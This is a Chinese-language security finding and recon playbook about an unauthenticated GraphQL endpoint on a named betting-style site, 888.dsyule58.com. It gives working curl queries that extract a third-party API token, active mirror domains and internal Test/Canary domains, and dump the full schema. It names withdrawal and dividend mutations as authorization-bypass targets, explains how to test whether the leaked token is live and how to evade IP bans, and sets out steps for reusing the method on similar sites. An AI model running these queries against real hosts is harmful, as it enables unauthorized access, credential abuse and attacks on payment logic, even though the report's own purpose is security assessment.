# 888.dsyule58.com /APIV2/GraphQL 未认证配置/域名清单泄露

## 定性
- 类别：info-expose（信息泄露 / 非预期访问验证）
- 严重度：High（泄露第三方计划单 API Token 与全量基础设施清单，且为 BFLA/资金接口验证提供完整 schema）
- 入口：`https://<HOST>/APIV2/GraphQL`（POST，`content-type: application/json`）
- 前置：端点可达即可，**无需登录、无需 Cookie/token**

## 指纹
- 响应头：`x-powered-by: PHP/5.6.40`、`server: nginx`、`access-control-allow-origin: *`、`whoami: Dachiyidun`（大池亿盾 CDN）
- 前端为 standalone SPA bundle（如 `/<assets>/standalone/index.html`），bundle 与 `/APIV2/GraphQL` 同源同接口

## 请求 1：Config（含凭据类信息）
```bash
curl -sk --noproxy '*' -H 'content-type: application/json' -X POST --data '{"query":"{ Config { platform_setting { plan_api_token plan_lottery_api_url plan_list_api_url plan_info_api_url } ios_download_url android_download_url pc_download_url service_live_link kline_trading_view_url web_socket_trading_view_url } }"}' https://<HOST>/APIV2/GraphQL
```
响应结构（敏感值已脱敏）：
```json
{"data":{"Config":{
  "platform_setting":{
    "plan_api_token":"<REDACTED>",
    "plan_lottery_api_url":"https://pubapi-v3.<plan-api-host>/v3/lotteries",
    "plan_list_api_url":"https://pubapi-v3.<plan-api-host>/v3/planList/planNameSet/1",
    "plan_info_api_url":"https://pubapi-v3.<plan-api-host>/v3/planInfo/format/kr"
  },
  "ios_download_url":"https://<mirror>/assets/standalone/index.html",
  "android_download_url":"https://<apk-short-link>",
  "pc_download_url":"https://<storage-host>/<path>/DSBooterx64.exe",
  "service_live_link":"https://<live-host>",
  "kline_trading_view_url":"https://standalone.<kline-host>/widgetembed",
  "web_socket_trading_view_url":"wss://li-hon.<kline-host>"
}}}
```
价值：第三方计划单 API Token 明文 + 计划单 API / 支付 / 下载分发 / K 线 / WSS 行情等外联基础设施清单。

可选字段：`date_line`、`service_live_link` 等同样匿名可读，可作为"响应确实来自本平台而非代理页"的旁证。

## 请求 2：DomainListV2（在用镜像域名清单）
```bash
curl -sk --noproxy '*' -H 'content-type: application/json' -X POST --data '{"query":"{ DomainListV2(get_pass_sysconfig:true){ id domain_name domain_status location is_use_for_patch allow_websocket } }"}' https://<HOST>/APIV2/GraphQL
```
响应：数组，每条含 `id / domain_name / domain_status=DomainStatusUsing / location / is_use_for_patch=1 / allow_websocket`。
本目标返回 20 条，形如：
- `https://888.dsyule03|05|10|25|26|41|58|61|62|74.com`
- `https://666.dsyule1170|2320|3627|3780|6166|8062|8200|8533|9276|9304.com`

`get_pass_sysconfig:true` 是关键参数：不传很可能只返回当前域或空数组。

## 请求 2b：按 domain_use_id 枚举官方清单外的 Test / Canary 内部环境（finding_id=17 追加）
`DomainListV2` 除 `get_pass_sysconfig` 外还接受 `domain_use_id / domain_device / domain_status` 三个过滤维度。把 `domain_use_id` 换成非生产枚举值，可以把不在在用清单里的内部环境域名单独拉出来：

```bash
# Test 环境
curl -sk --noproxy '*' -H 'content-type: application/json' -X POST \
  --data '{"query":"{ DomainListV2 (get_pass_sysconfig:true domain_use_id: DomainUseIndexTest domain_device:[DomainDeviceAll,DomainDevicePc] domain_status:[DomainStatusUsing,DomainStatusBackup,DomainStatusAbnormal]) { id domain_name domain_status location } }"}' \
  'https://<HOST>/APIV2/GraphQL?l=zh-cn&pf=web&udid=qatest123'

# Canary 环境：把 domain_use_id 换成 DomainUseIndexCanary 重发
```
实测返回（已脱敏）：
```json
{"data":{"DomainListV2":[{"id":2,"domain_name":"https://vip-krnweb.<internal>.games","domain_status":"DomainStatusBackup","location":"DomainLocationOverseas"}]}}
{"data":{"DomainListV2":[{"id":4,"domain_name":"https://krnc.<internal-staging>.com","domain_status":"DomainStatusBackup","location":"DomainLocationOverseas"}]}}
```
要点：
- 这两个域名**不在**请求 2 的 20 条在用清单内，属官方清单外的内部 Test/Canary 入口，是后续定向探测内部测试环境的跳板。
- `domain_status` 必须带上 `DomainStatusBackup` / `DomainStatusAbnormal`，否则 Backup 状态的内部域会被过滤掉（内部环境常年是备用状态）。
- 枚举取值从 schema/报错回显里取全集后逐个替换（Test / Canary / Dev / Staging / Pre 等命名规律）。

## 请求 3：schema 全量自省
```bash
# 类型总览
curl -sk --noproxy '*' -H 'content-type: application/json' -X POST \
  --data '{"query":"{__schema{queryType{name} mutationType{name} types{name kind}}}"}' https://<HOST>/APIV2/GraphQL

# Query 字段（本例 100 个）
curl -sk --noproxy '*' -H 'content-type: application/json' -X POST \
  --data '{"query":"{__type(name:\"Query\"){fields{name args{name type{name kind ofType{name kind}}}}}}"}' https://<HOST>/APIV2/GraphQL

# Mutation 字段（本例 183 个）
curl -sk --noproxy '*' -H 'content-type: application/json' -X POST \
  --data '{"query":"{__type(name:\"Mutation\"){fields{name args{name type{name kind ofType{name kind}}}}}}"}' https://<HOST>/APIV2/GraphQL
```
本目标：`__schema` 返回 977 个类型；`Query` 100 字段、`Mutation` 183 字段。
Mutation 中观察到资金/配置类：`ConfirmWithdraw`、`AddWithdrawOrder`、`BatchModifyUserSetting`、`ModifyUserDividendSetting` —— 全部列入 BFLA 候选，但**不要拿真实 id 试**，用不存在的 id 做无副作用探测。

## 请求 4：泄露出来的第三方凭据怎么验活（别虚报）
1. 先确认 vendor 端点可达：本例 `GET https://pubapi-v3.<plan-api-host>/v3/lotteries` 无令牌即 `HTTP/2 200 {"code":0,"message":"success","data":{"lotteries":{...}}}` —— 这是**公开端点**，只能证明 vendor 活着，不能证明令牌有效。
2. 再带 `plan_api_token` 打需要鉴权的 plan 接口。本例 `/v3/planList/...`、`/v3/planInfo/...` 返回 `require field: lottery`，说明 vendor 还要求业务字段，需补齐后才谈令牌可用性。
3. 未完成验活前，报告一律写「泄露的凭据（待验活）」，不要写成「已验证可用令牌」。

## 判据与证伪
- 成立：HTTP 200，`data.Config` / `data.DomainListV2` 有真实业务值；`__schema.types` 数量级合理（数百）。
- 不成立：返回 `error_code 10004`「用户尚未登入」（该字段走鉴权，例如 `AdminPushLoginTokenInfo`），或 data 恒为 null。
- 假阴性来源：本地/平台代理拦截把响应替换成代理页 → 必须 `--noproxy '*'`；主站按出口 IP 封禁 → 改打 DomainListV2 里的任一镜像域名（同 bundle、同接口）。

## 影响
- 凭据类：第三方计划单 API Token 可直接用于对外 API 冒用/伪造计划单数据（待验活）。
- 测绘类：20 个在用镜像域名 + 下载分发 / K 线 / WSS / 支付外联域名 → 镜像站横向入口、钓鱼与社工面。
- 内部环境类：`domain_use_id` 枚举可拿到官方清单外的 Test/Canary 域名 → 内部测试环境入口暴露，常伴随调试开关、弱鉴权与未上线接口。
- 暴露面：全量 schema 让 BFLA、注入、资金逻辑（提现确认、分红设置）验证从盲测变为定点。

## 复用建议
1. 同类 PHP 站群先探 `/APIV2/GraphQL`、`/graphql`、`/api/graphql` 三条路径，一条被判死不代表其余不可用。
2. `DomainListV2` 一定要试 `get_pass_sysconfig:true` **加** `domain_use_id` 多值枚举，两档都打才拿全（在用清单 + 内部环境）。
3. 自省开着时**先拿 Mutation 列表再谈危害**，只读 query 措辞，mutation 一律用不存在 id。
4. 落盘/上报前把 `plan_api_token`、下载 token 等替换为 `<REDACTED>`。